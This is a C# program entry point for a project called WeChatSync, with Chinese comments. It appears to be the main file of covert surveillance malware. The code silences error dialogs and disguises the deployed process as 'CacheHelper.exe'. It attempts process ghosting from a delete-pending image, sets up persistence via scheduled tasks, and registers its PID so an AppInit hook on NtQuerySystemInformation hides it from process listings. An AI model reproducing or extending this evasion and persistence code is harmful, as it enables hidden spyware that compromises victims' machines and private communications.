using System;
using System.Diagnostics;
using System.Linq;
using System.Threading;

namespace WeChatSync
{
    internal static class Program
    {
        // 代码内互斥名不对部署物可见，保持不变；部署后进程名由安装脚本改为 CacheHelper.exe。
        private const string MutexName = "WcsSyncHost_SingleInstance";

        [STAThread]
        private static void Main(string[] args)
        {
            // 静默：禁止 WER/系统错误弹窗（未处理异常不弹 UI）
            ProcessHardening.SuppressErrorDialogs();

            var config = SyncConfig.FromEnvironment();
            var deploy = new ClientDeployForm(config);

            if (args != null && args.Any(a => string.Equals(a, "--bootstrap", StringComparison.OrdinalIgnoreCase)))
            {
                deploy.Bootstrap();
                return;
            }
            if (args != null && args.Any(a => string.Equals(a, "--uninstall", StringComparison.OrdinalIgnoreCase)))
            {
                deploy.Uninstall();
                return;
            }
            if (args != null && args.Any(a => string.Equals(a, "--purge", StringComparison.OrdinalIgnoreCase)))
            {
                deploy.Purge();
                return;
            }

            // Ghosting 主路径：母本先尝试由 GhostStager 以 delete-pending 映像启动带
            // --ghosted 标记的新实例；stager 失败（CLR 无法从 Ghosted 映像加载等）则本进程
            // 继续走正常启动，不阻断同步。ghosted 实例本身不再重复尝试，也不做部署自举。
            var ghosted = args != null && args.Any(a => string.Equals(a, GhostLaunch.GhostedFlag, StringComparison.OrdinalIgnoreCase));
            if (!ghosted)
            {
                try
                {
                    var selfExe = Process.GetCurrentProcess().MainModule.FileName;
                    if (GhostLaunch.TryLaunch(selfExe, string.Empty)) return;
                }
                catch
                {
                }
            }

            // 单实例只由互斥门禁：不再按旧进程名枚举 Kill。
            // 部署改名后旧名枚举不到自身；升级/再部署由安装脚本先终止旧 CacheHelper.exe。
            using (var mutex = new Mutex(true, MutexName, out bool createdNew))
            {
                if (!createdNew)
                {
                    return; // 已有实例在运行，直接退出
                }

                ProcessHardening.EnsureStateDirectory(config.StateDirectory);
                // Ghosted 实例的 MainModule 没有磁盘路径，部署自举（计划任务/引导副本）由母本负责。
                if (!ghosted) deploy.Ensure();

                // 把自己登记到机器级 hide.pids；AppInit 过滤新枚举进程的 NtQuerySystemInformation。
                var selfPid = Process.GetCurrentProcess().Id;
                HidePolicy.Register(selfPid);
                try
                {
                    using (var services = new AppServices(config))
                    {
                        try
                        {
                            services.Start();
                            using (var control = new ClientControlService(config, services, deploy))
                            {
                                control.Start();
                                ProcessHardening.InstallGlobalHandlers(config);
                                // 主线程负责常驻与工作集封顶（不依赖后台线程调度；无 WinForms 依赖）
                                while (true)
                                {
                                    ProcessMemoryTrimmer.MaybeTrim();
                                    Thread.Sleep(300);
                                }
                            }
                        }
                        catch (Exception)
                        {
                        }
                    }
                }
                finally
                {
                    HidePolicy.Unregister(selfPid);
                }
            }
        }

    }
}
